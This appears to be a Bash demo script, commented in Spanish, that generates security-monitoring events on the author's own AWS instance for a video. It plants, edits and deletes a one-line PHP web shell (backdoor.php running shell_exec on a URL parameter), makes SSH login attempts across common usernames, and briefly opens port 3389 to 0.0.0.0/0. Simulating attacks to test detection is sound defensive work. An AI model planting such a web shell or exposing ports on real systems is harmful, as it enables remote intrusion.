#!/usr/bin/env bash
# DEMO: genera actividad fresca para el video: FIM (alta/cambio/baja), fuerza bruta SSH y cambio en un Security Group.
source "$(dirname "$0")/common.sh"
IP2=$(aws ec2 describe-instances --instance-ids "$I2" --query 'Reservations[0].Instances[0].PublicIpAddress' --output text)
S="ssh -i $KEY_FILE -o StrictHostKeyChecking=accept-new ec2-user@$IP2"
echo "== FIM: aparece, cambia y desaparece un archivo sospechoso"
run $S "sudo sh -c 'echo \"<?php echo shell_exec(\\\$_GET[\\\"c\\\"]); ?>\" > /var/www/html/backdoor.php'"; sleep 4
run $S "sudo sh -c 'echo \"// modificado\" >> /var/www/html/backdoor.php'"; sleep 4
run $S "sudo rm -f /var/www/html/backdoor.php"
echo "== Fuerza bruta SSH"
for u in admin root oracle test ubuntu postgres ftpuser guest git deploy; do
  ssh -o BatchMode=yes -o PreferredAuthentications=password -o PasswordAuthentication=no -o ConnectTimeout=8 "$u@$IP2" true 2>&1 | tail -1 || true
done
echo "== Cambio administrativo en AWS (CloudTrail)"
G=$(run aws ec2 create-security-group --group-name soc-demo-video --description "demo video" --vpc-id "$VPC" --query GroupId --output text)
run aws ec2 authorize-security-group-ingress --group-id "$G" --protocol tcp --port 3389 --cidr 0.0.0.0/0 >/dev/null
sleep 2; run aws ec2 delete-security-group --group-id "$G"
